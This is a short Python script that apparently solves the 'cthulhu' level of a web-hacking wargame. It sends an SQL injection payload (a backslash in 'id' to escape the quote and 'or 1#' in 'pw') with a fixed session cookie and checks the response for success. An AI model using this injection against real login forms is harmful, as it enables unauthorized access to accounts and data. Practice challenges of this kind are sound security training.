import requests

url = "https://modsec.rubiya.kr/chall/cthulhu_c26ae41c4af4c2d7b21c19cbb9009604.php"

res = requests.get(url, params={
    'id': '\\',
    'pw': 'or 1#'
}, cookies={'PHPSESSID': '63bga6m2e2u6lk6v5tijlodtg3'})

if "clear" in res.text.lower():
    print("> Success")